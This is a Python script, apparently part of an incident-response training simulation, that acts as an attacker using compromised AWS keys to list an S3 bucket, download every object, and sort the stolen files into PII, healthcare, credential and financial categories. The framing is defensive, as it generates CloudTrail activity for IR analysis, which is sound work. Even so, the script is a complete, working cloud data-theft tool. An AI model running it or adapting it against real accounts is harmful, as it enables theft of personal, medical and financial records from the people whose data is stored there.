#!/usr/bin/env python3
"""
Data Exfiltration Script - Phase 3 of Simulated Attack
-------------------------------------------------------
Simulates attacker downloading sensitive data from S3 buckets.

MITRE ATT&CK:
- T1530: Data from Cloud Storage Object
- T1537: Transfer Data to Cloud Account

Author: Imam (IR Simulation Project)
Date: 2026-02-11
"""

import boto3
import json
import os
from datetime import datetime, timezone
from botocore.exceptions import ClientError
import time

class AttackerDataExfiltration:
    def __init__(self, access_key, secret_key, region='us-east-1'):
        """Initialize attacker session with compromised credentials."""
        self.session = boto3.Session(
            aws_access_key_id=access_key,
            aws_secret_access_key=secret_key,
            region_name=region
        )
        self.region = region
        self.actions = []
        self.exfiltrated_files = []
        
    def log_action(self, action, details, success=True):
        """Log attacker actions."""
        entry = {
            'timestamp': datetime.now(timezone.utc).isoformat(),
            'action': action,
            'success': success,
            'details': details
        }
        self.actions.append(entry)
        
        status = "✓" if success else "✗"
        print(f"[{status}] {action}: {details}")
        
    def load_reconnaissance_data(self):
        """Load target buckets from reconnaissance phase."""
        print("\n" + "="*60)
        print("PHASE 1: Loading Target Information")
        print("="*60)
        
        try:
            with open('attack-simulation/reconnaissance-report.json', 'r') as f:
                recon_data = json.load(f)
                
            self.target_buckets = recon_data.get('discovered_buckets', [])
            
            print(f"[*] Loaded reconnaissance data")
            print(f"[*] Target buckets identified: {len(self.target_buckets)}")
            
            for bucket in self.target_buckets:
                print(f"    - {bucket}")
                
            return True
            
        except FileNotFoundError:
            print("[!] Reconnaissance report not found - discovering targets now...")
            self.target_buckets = []
            return False
            
    def enumerate_target_files(self, bucket_name):
        """List all files in target bucket."""
        print(f"\n  📦 Enumerating bucket: {bucket_name}")
        
        s3 = self.session.client('s3')
        files = []
        
        try:
            # List all objects in bucket
            paginator = s3.get_paginator('list_objects_v2')
            pages = paginator.paginate(Bucket=bucket_name)
            
            for page in pages:
                if 'Contents' in page:
                    for obj in page['Contents']:
                        files.append({
                            'key': obj['Key'],
                            'size': obj['Size'],
                            'last_modified': obj['LastModified'].isoformat()
                        })
                        
            self.log_action(
                'ListObjectsV2',
                f"Found {len(files)} files in {bucket_name}"
            )
            
            print(f"    Files found: {len(files)}")
            
            return files
            
        except ClientError as e:
            self.log_action('ListObjectsV2', str(e), success=False)
            return []
            
    def download_sensitive_files(self, bucket_name, files):
        """Download files from target bucket."""
        print(f"\n  💾 Exfiltrating data from: {bucket_name}")
        
        s3 = self.session.client('s3')
        
        # Create local directory for stolen data
        exfil_dir = f'attack-simulation/exfiltrated-data/{bucket_name}'
        os.makedirs(exfil_dir, exist_ok=True)
        
        downloaded_count = 0
        total_bytes = 0
        
        for file_info in files:
            key = file_info['key']
            size = file_info['size']
            
            # Skip directory markers (0 bytes)
            if size == 0:
                continue
                
            try:
                # Download file
                local_path = os.path.join(exfil_dir, os.path.basename(key))
                
                s3.download_file(bucket_name, key, local_path)
                
                self.log_action(
                    'GetObject',
                    f"Downloaded {key} ({size} bytes)"
                )
                
                self.exfiltrated_files.append({
                    'bucket': bucket_name,
                    'key': key,
                    'size': size,
                    'local_path': local_path
                })
                
                print(f"    ✓ {key} ({size} bytes)")
                
                downloaded_count += 1
                total_bytes += size
                
                time.sleep(1)  # Realistic delay between downloads
                
            except ClientError as e:
                error_code = e.response['Error']['Code']
                print(f"    ✗ {key} - Error: {error_code}")
                self.log_action('GetObject', f"{key}: {error_code}", success=False)
                
        print(f"\n    Summary:")
        print(f"    - Files downloaded: {downloaded_count}")
        print(f"    - Total size: {total_bytes:,} bytes ({total_bytes/1024:.2f} KB)")
        
        return downloaded_count, total_bytes
        
    def analyze_stolen_data(self):
        """Analyze what sensitive data was obtained."""
        print("\n" + "="*60)
        print("PHASE 4: Analyzing Stolen Data")
        print("="*60)
        
        data_types = {
            'pii': 0,
            'healthcare': 0,
            'credentials': 0,
            'financial': 0,
            'other': 0
        }
        
        for file_info in self.exfiltrated_files:
            key = file_info['key'].lower()
            
            if 'customer' in key or 'pii' in key or '.csv' in key:
                data_types['pii'] += 1
            elif 'patient' in key or 'health' in key or 'medical' in key:
                data_types['healthcare'] += 1
            elif 'api' in key or 'key' in key or 'credential' in key or 'password' in key:
                data_types['credentials'] += 1
            elif 'transaction' in key or 'payment' in key or 'financial' in key:
                data_types['financial'] += 1
            else:
                data_types['other'] += 1
                
        print("\n  Data Classification:")
        print(f"    - PII/Customer Data: {data_types['pii']} files")
        print(f"    - Healthcare Records: {data_types['healthcare']} files")
        print(f"    - Credentials/API Keys: {data_types['credentials']} files")
        print(f"    - Financial Data: {data_types['financial']} files")
        print(f"    - Other: {data_types['other']} files")
        
        # Calculate potential records exposed
        total_records = 0
        for file_info in self.exfiltrated_files:
            if file_info['key'].endswith('.csv'):
                # Estimate ~1000 bytes per record
                estimated_records = file_info['size'] // 100
                total_records += estimated_records
                
        print(f"\n  Estimated Records Exposed: ~{total_records}")
        
        return data_types
        
    def save_exfiltration_report(self):
        """Save detailed exfiltration report."""
        total_size = sum(f['size'] for f in self.exfiltrated_files)
        
        report = {
            'exfiltration_timestamp': datetime.now(timezone.utc).isoformat(),
            'total_files_stolen': len(self.exfiltrated_files),
            'total_bytes_stolen': total_size,
            'total_kb_stolen': round(total_size / 1024, 2),
            'target_buckets': self.target_buckets,
            'exfiltrated_files': self.exfiltrated_files,
            'total_actions': len(self.actions),
            'actions': self.actions
        }
        
        output_file = 'attack-simulation/exfiltration-report.json'
        with open(output_file, 'w') as f:
            json.dump(report, f, indent=2)
            
        print("\n" + "="*60)
        print("✓ Data Exfiltration Complete!")
        print(f"✓ Report saved to: {output_file}")
        print(f"✓ Files stolen: {len(self.exfiltrated_files)}")
        print(f"✓ Total data exfiltrated: {total_size:,} bytes ({total_size/1024:.2f} KB)")
        print(f"✓ Total API calls made: {len(self.actions)}")
        print("="*60)
        
def main():
    print("""
    ╔════════════════════════════════════════════════════════════╗
    ║       SIMULATED ATTACK - DATA EXFILTRATION PHASE           ║
    ║                                                            ║
    ║  This script simulates an attacker downloading sensitive  ║
    ║  data from S3 buckets after gaining unauthorized access.  ║
    ║                                                            ║
    ║  MITRE ATT&CK: T1530 - Data from Cloud Storage Object     ║
    ║                                                            ║
    ║  All activity is logged to CloudTrail for IR analysis.    ║
    ╚════════════════════════════════════════════════════════════╝
    """)
    
    # Load compromised credentials
    print("[*] Loading compromised credentials...")
    
    creds = {}
    with open('attack-simulation/compromised-credentials.txt', 'r') as f:
        for line in f:
            if '=' in line and not line.startswith('#'):
                key, value = line.strip().split('=', 1)
                creds[key] = value
                
    access_key = creds['AWS_ACCESS_KEY_ID']
    secret_key = creds['AWS_SECRET_ACCESS_KEY']
    target_bucket = creds.get('TARGET_BUCKET', 'customer-data-027929660855')
    
    print(f"[*] Using access key: {access_key[:10]}...")
    print(f"[*] Primary target: {target_bucket}")
    print("[*] Beginning data exfiltration...\n")
    
    # Initialize attacker
    attacker = AttackerDataExfiltration(access_key, secret_key)
    
    # Execute exfiltration
    try:
        # Load reconnaissance data
        attacker.load_reconnaissance_data()
        
        print("\n" + "="*60)
        print("PHASE 2: Target Enumeration")
        print("="*60)
        
        # Focus on the sensitive data bucket
        target_files = attacker.enumerate_target_files(target_bucket)
        
        if target_files:
            print("\n" + "="*60)
            print("PHASE 3: Data Exfiltration")
            print("="*60)
            
            attacker.download_sensitive_files(target_bucket, target_files)
            
            # Analyze what was stolen
            attacker.analyze_stolen_data()
        else:
            print("[!] No files found in target bucket")
            
        # Save report
        attacker.save_exfiltration_report()
        
        print("\n[*] Attack complete - sensitive data successfully exfiltrated")
        print(f"[*] Stolen data location: attack-simulation/exfiltrated-data/")
        
    except KeyboardInterrupt:
        print("\n[!] Exfiltration interrupted by user")
    except Exception as e:
        print(f"\n[!] Error during exfiltration: {e}")
        import traceback
        traceback.print_exc()
        
if __name__ == "__main__":
    main()
